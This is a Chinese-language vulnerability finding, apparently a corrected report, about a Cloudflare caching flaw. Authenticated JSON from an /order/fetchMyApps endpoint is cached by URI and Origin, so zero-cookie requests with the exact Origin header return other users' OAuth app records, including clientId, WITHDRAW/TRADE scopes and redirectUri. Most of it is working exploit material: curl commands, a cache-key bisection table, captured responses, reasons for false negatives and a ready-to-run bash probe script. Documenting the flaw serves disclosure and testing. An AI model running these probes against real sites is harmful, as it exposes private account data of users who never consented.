# Cloudflare 按 (字面 URI + Origin) 缓存已认证 JSON → 零 Cookie 跨用户读取

> 本条为 **finding 3907 的修正版**：原结论「裸 URI 零 Cookie 直接 GET 即读回他人数据」不成立于无 Origin 情形。
> 无 Origin → 55B `[{"status":0,"msg":"Looks like you are not logged in"}]`；必须补 `Origin: https://<HOST>` 才落到持有他人数据的缓存槽。
> PoC 少写这一行 = 假阴性。

## 0. 前置条件
- 站点前置 Cloudflare，目标 API 落在会被缓存的路径策略内
- 接口返回**按会话个性化**的 JSON（同一 URL 不同 Cookie 不同内容）
- 该 `Origin` 槽近期被任一已登录会话预热过（按 CF TTL；实测 age 941s 仍 HIT）
- 零账号、零 Cookie 即可；`Origin` 是普通请求头，不是凭据
- **必须 `curl --noproxy '*'` 直连**：平台 mitmproxy 对该类站点 CONNECT 恒 502，走代理 = 全阴性假结论
- 只读 GET，串行间隔 ≥2s

## 1. 主判据：零 Cookie + 精确 Origin
```bash
H='https://<HOST>'; EP='/order/fetchMyApps'
curl -sS --noproxy '*' -D /tmp/h1 -o /tmp/b1 \
  -H 'Origin: https://<HOST>' \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36' \
  -H 'Accept: */*' \
  "$H$EP"
grep -iE 'cf-cache-status|^age:|content-type|content-length|etag' /tmp/h1; head -c 600 /tmp/b1
```
命中档：
```
HTTP/2 200
content-type: application/json; charset=utf-8
content-length: 2951
server: cloudflare
cf-cache-status: HIT
age: 941
etag: W/"b87-gB/OORVplxh+InMj4qkcKvMc4Aw"

[{"status":1,"data":[{"id":3144,"name":"...","clientId":"...","isLive":-1,
  "scope":"WITHDRAW,TRADE","redirectUri":"https://<HOST>"}, ...共 14 条]}]
```
判据三件套缺一不可：
1. `cf-cache-status: HIT` 且 `age > 0`
2. 正文是**已认证业务对象**（他人 clientId / scope / redirectUri / isLive），不是未登录错误体
3. 同一 Origin 下，带真实会话 Cookie 与零 Cookie 的响应**逐字节相同**（同 etag / 同 md5）

## 2. 缓存键维度二分（全部零 Cookie，必做）
| 请求 | 响应 | cf-cache-status |
|---|---|---|
| `Origin: https://<HOST>` | 已认证体（如 2951B / 14 条） | **HIT** |
| 无 Origin | 55B `not logged in` | HIT（另一槽） |
| `Origin: https://www.<HOST>` | 55B `not logged in` | HIT（另一槽） |
| `Origin: https://evil.example` | 55B `not logged in` | **MISS** |
| `Origin: null` | 55B `not logged in` | **MISS** |

⇒ 缓存键含 Origin，且只有**精确值** `https://<HOST>` 映射到持有他人数据的槽。换 Origin 就是换槽，不是换身份。

## 3. 证明 Cookie 不在缓存键内（公共槽，不是本人回显）
- 真实有效会话 Cookie（`session-*` + `_csrf` + `XSRF-TOKEN`）+ `Origin: https://<HOST>` → 与零 Cookie 同 Origin 响应**完全一致**（同 etag、同 md5）
- 真实会话 Cookie + **无 Origin** → 55B 未登录体（命中公共未登录槽，未触源站）
⇒ 同一 Origin 槽对所有人返回同一份已认证体，请求者身份完全无关。

## 4. 反向对照：query 入键
```bash
curl -sS --noproxy '*' -D - "$H$EP?cb=$RANDOM"
# → cf-cache-status: MISS + 55B not logged in
```
任何 query（含随机 cachebuster）都会脱离共享槽。前端调用无任何 cachebuster（全量 JS grep `cb=|cachebuster|cacheBust|nocache|_t=` 零命中；调用形如 `` e=>L(`${base}/order${suffix}/fetchMyApps`, e) ``，fetch 封装 `fetch(url,{method:"GET",credentials:"include",cache:"no-store",headers:{Cache-Control:"no-store",Pragma:"no-store"}})`）。
**注意：请求头带 `Cache-Control: no-store` 不能排除本漏洞 —— Cloudflare 仍照样缓存，HIT 即反证。**

## 5. 泄露字段与利用边界（如实）
泄露字段：`id`（可用于 update/delete 对象定位）、`clientId`、`scope`（含 `WITHDRAW` / `WITHDRAW,TRADE`）、`redirectUri`、`isLive`、`name`、`logo`、`policy_page`、`tos_page`、`description`、`whitelisted_api`。
- **clientSecret 未泄露**，不要声称。
- 授权码劫持链需 `oauth.<HOST>` 可用；本次该子域整体 HTTP 522（`/`、`/oauth/authorize`、`/.well-known/openid-configuration` 全 522），无法换 token —— 属环境阻断，不是漏洞不存在。
- 仅凭 clientId 打商户面通常过不了服务端 secret 闸门（同任务静态/动态均证否 56B 门），不要把它当直达钥匙。

## 6. 同族端点不可复制（必须逐端点重测）
同一 `/order/` 前缀下 11 个端点匿名扫：`getSubmittedDetails`(58B)、`getBalance`/`getLockedBalance`/`getPortfolio`(60B)、`getUserName`(71B)、`getMyReferralID`(60B) 均为登录墙（cf=validate control）；`withdrawDetails`/`fetchWhiteListedAddress`/`listKeysAvailable`/`getWithdrawalHistoryINRLatest`/`listOrder`/`fetchMyDepositLimit` 均 404。
⇒ `fetchMyApps` 是该路径策略下唯一落入 CF 缓存的端点；**缓存类结论只能按端点级下，不能按路径前缀外推**。

## 7. 失败 / 假阴性原因（按概率排序）
1. 漏写 `Origin: https://<HOST>` → 必然只拿到 55B 未登录体（最常见的假阴性）
2. 走了平台/企业代理 → 响应被改写或 CONNECT 502；必须 `--noproxy '*'`
3. 请求里加了任意 query → 必然 MISS
4. 槽位刚被未登录请求刷新成 55B → 等下一次已登录会话预热；或改用该站真实前端页面产生的请求复现
5. 站点未前置 Cloudflare，或该路径策略为 `DYNAMIC` / `BYPASS` / `validate control` → 本条不成立
6. 只看 `HIT` 就立案：公共 404/错误页也会 HIT，必须核对正文含他人私有字段
7. Origin 用了 `https://www.<HOST>` 或 `null` → 命中别的槽/直接 MISS

## 8. 最小可复跑脚本
```bash
#!/usr/bin/env bash
H="${1:-https://<HOST>}"; EP="${2:-/order/fetchMyApps}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
probe(){ echo "== $1"; shift; curl -sS --noproxy '*' -m 20 -D /tmp/h -o /tmp/b -A "$UA" "$@"; \
  grep -iE 'HTTP/|cf-cache-status|^age:|content-length|etag' /tmp/h; echo "body: $(head -c 200 /tmp/b)"; echo; }
probe 'A zero-cookie + Origin'   -H "Origin: $H" "$H$EP"; sleep 2
probe 'B zero-cookie no Origin'  "$H$EP"; sleep 2
probe 'C origin www'             -H "Origin: https://www.${H#https://}" "$H$EP"; sleep 2
probe 'D origin evil (MISS)'     -H 'Origin: https://evil.example' "$H$EP"; sleep 2
probe 'E query cachebuster'      -H "Origin: $H" "$H$EP?cb=$RANDOM"
# 判据：A=HIT+已认证对象；B/C=HIT+55B；D=MISS+55B；E=MISS+55B
```